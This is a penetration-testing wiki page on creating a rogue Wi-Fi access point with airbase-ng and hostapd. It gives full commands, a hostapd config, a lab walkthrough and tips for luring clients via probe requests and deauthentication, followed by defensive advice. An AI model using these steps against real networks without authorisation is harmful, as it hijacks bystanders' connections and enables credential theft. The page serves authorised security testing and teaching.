# Fake Access Point Creation

Standing up a rogue "soft" access point that advertises an SSID a target client is looking for, so the client associates to the attacker and becomes reachable for client-side attacks such as Caffe-Latte, Hirte, and Evil Twin.

## Overview

A fake (rogue/soft) access point is an attacker-controlled AP created in software on a wireless adapter placed in master/AP mode. It does not need to sit near — or even know about — the client's real network. Instead, it broadcasts a beacon (or answers probe requests) for an SSID the client already trusts, and the client's auto-join logic connects to it. Once associated, the client hands the attacker the position of "the network," which is the launch point for [Caffe-Latte](Caffe-Latte-Attack.md), Hirte, credential capture, and man-in-the-middle.

- Built with `airbase-ng` (aircrack-ng suite) or `hostapd` (full-featured AP daemon)
- SSID is chosen from the client's probe requests / Preferred Network List (PNL)
- Works even when the legitimate AP is off, distant, or nonexistent
- The vehicle for client-side WEP attacks and Evil-Twin phishing

---

## Theory

Wi-Fi clients are chatty. To reconnect quickly, most devices actively probe for the SSIDs saved in their PNL, sending directed or broadcast **probe requests** such as "Is `CorpWifi` here?" The 802.11 standard never asks the AP to prove it is the real one during association for open or WEP networks — the client trusts any AP that answers with the right SSID. A fake AP exploits this trust:

1. The adapter is put into monitor mode to observe probe requests.
2. The attacker reads the SSIDs clients are searching for.
3. The attacker starts an AP advertising one of those SSIDs (matching encryption).
4. The client, believing it found a saved network, associates automatically.

Because association happens before any key is proven (open/WEP) or before the four-way handshake completes (WPA-PSK, where a fake AP can still solicit a handshake for offline cracking), the attacker gains a foothold regardless of whether they know the password.

> **Note:** The client's own memory of a trusted SSID is the vulnerability. The fake AP simply answers to a name the client already loves.

---

## How It Works

1. Enable monitor mode on the wireless adapter.
2. Sniff probe requests to learn which SSIDs nearby clients want (`airodump-ng`).
3. Choose a target SSID from that list (or from a known engagement scope).
4. Launch the soft AP with the chosen SSID, channel, and encryption to match the client's expectation.
5. The soft AP creates a virtual wired interface (`at0` with airbase-ng) bridging captured traffic.
6. The client associates; from here run the intended client-side attack (Caffe-Latte, Hirte, Evil Twin, DHCP + MITM).

---

## Commands

### Method A — airbase-ng (aircrack-ng suite)

```bash
airmon-ng start wlan0
airbase-ng -c <CH> -e "<TARGET_SSID>" wlan0mon
```

| Flag | Meaning |
|---|---|
| `-c` | Channel the fake AP operates on |
| `-e` | ESSID (SSID) to advertise |
| `-W 1` | Advertise WEP in beacons (for WEP client attacks) |
| `-L` | Enable the Caffe-Latte WEP attack |
| `-N` | Enable the Hirte (cfrag) client attack |
| `-P` | Respond to **all** probe requests (KARMA-style, any SSID) |
| `-a <MAC>` | Set the BSSID (fake AP MAC) |

airbase-ng creates a tap interface (default `at0`) you then bring up and hand an IP/DHCP:

```bash
ifconfig at0 up
ifconfig at0 10.0.0.1 netmask 255.255.255.0
```

### Method B — hostapd (full AP daemon)

Create a config file `fakeap.conf`:

```text
interface=wlan0
driver=nl80211
ssid=TARGET_SSID
hw_mode=g
channel=6
```

Start it:

```bash
hostapd fakeap.conf
```

For a WPA2 personal fake AP (to solicit handshakes), add:

```text
wpa=2
wpa_passphrase=whateverpass
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
```

### Discovering SSIDs to advertise

```bash
airodump-ng wlan0mon
```

The lower "PROBES" column lists the SSIDs each client is searching for — pick from there.

---

## Example / Lab Walkthrough

Goal: get a roaming laptop that saved `CorpWifi` (WEP) to associate to our soft AP on channel 6.

Enable monitor mode and confirm the client is probing:

```bash
airmon-ng start wlan0
airodump-ng wlan0mon
```

```text
BSSID              STATION            PROBES
(not associated)   5E:99:CF:4B:85:5C  CorpWifi,HomeNet
```

Stand up the fake WEP AP:

```bash
airbase-ng -c 6 -e "CorpWifi" -W 1 wlan0mon
```

```text
Created tap interface at0
Trying to broadcast SSID: CorpWifi
Client 5E:99:CF:4B:85:5C associated (WEP) to ESSID: "CorpWifi"
```

The client is now associated. From here, add `-L` to run Caffe-Latte, or bring up `at0` with DHCP for an Evil-Twin MITM.

---

## Best Practices

- Sniff probe requests first — advertise an SSID a client actually wants, not a guess.
- Match encryption to the client's expectation: WEP client needs `-W 1`, WPA client needs a WPA config.
- Put the fake AP on a clear channel and, if possible, boost signal so it out-competes the real AP.
- Combine with a [deauthentication attack](../Wireless-Denial-of-Service-Attacks/Deauthentication-Attacks.md) against the real AP to push clients into a roaming/probing state.
- Give the tap interface a DHCP server (dnsmasq) if you intend to route or MITM the client.
- Use a dedicated adapter that reliably supports AP/master mode (many cheap chipsets do not).

---

## Security Considerations

- A fake AP is indistinguishable to a naive client from the real one — this is the core weakness of open/WEP/PSK trust models.
- Defenders should deploy a Wireless IDS (WIDS) that flags duplicate SSIDs, unexpected BSSIDs, and beacon anomalies.
- Clients should disable auto-join for open/legacy networks and prune stale PNL entries.
- 802.1X/WPA2-Enterprise with server-certificate validation stops the client from trusting an unverified AP.
- Only operate a rogue AP within an authorised engagement scope — broadcasting others' SSIDs may be illegal.

> **Warning:** A fake AP hijacks client associations and can capture credentials. Run it only against devices you are explicitly authorised to test, on an isolated channel/scope, so you do not disrupt bystanders' networks.

---

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| Adapter won't start AP | Chipset lacks master mode | Use a known AP-capable adapter |
| Client never associates | SSID/encryption mismatch | Re-check exact SSID and `-W`/WPA settings |
| `at0` has no traffic | Interface down / no DHCP | `ifconfig at0 up`, run a DHCP server |
| hostapd exits immediately | Interface busy (NetworkManager) | `airmon-ng check kill` first |
| Beacons not seen by client | Wrong or crowded channel | Move to a clear channel, raise TX power |

---

## References

- Aircrack-ng airbase-ng: https://www.aircrack-ng.org/doku.php?id=airbase-ng
- hostapd documentation: https://w1.fi/hostapd/
- Ramachandran & Ahmad — "Caffe Latte with a Free Topping of Cracked WEP" (Toorcon 2007)

---

## Related
- [Caffe-Latte-Attack](Caffe-Latte-Attack.md) — uses the fake AP to attack a disconnected WEP client
- [Client-Side-Wireless-Attacks](Client-Side-Wireless-Attacks.md) — the family of attacks the fake AP enables
- [Attacking-Disconnected-Clients](Attacking-Disconnected-Clients.md) — targeting clients via their PNL and probes
- [Fake-Access-Point(Evil-Twin-Attack)](../Wireless-MITM-and-Rogue-Access-Points/Fake-Access-Point(Evil-Twin-Attack).md) — impersonating a live network for MITM
- [Airbase-ng](../Wireless-MITM-and-Rogue-Access-Points/Airbase-ng.md) — soft-AP tool used here
- [Hostapd](../Wireless-MITM-and-Rogue-Access-Points/Hostapd.md) — full-featured AP daemon alternative
- [Deauthentication-Attacks](../Wireless-Denial-of-Service-Attacks/Deauthentication-Attacks.md) — forces clients into a probing/roaming state
- [Hidden-SSID-Discovery](../Wireless-Reconnaissance-and-Traffic-Analysis/Hidden-SSID-Discovery.md) — clients leaking saved SSIDs in probe requests
- [Caffe-Latte Attack](Readme.md) — parent module index
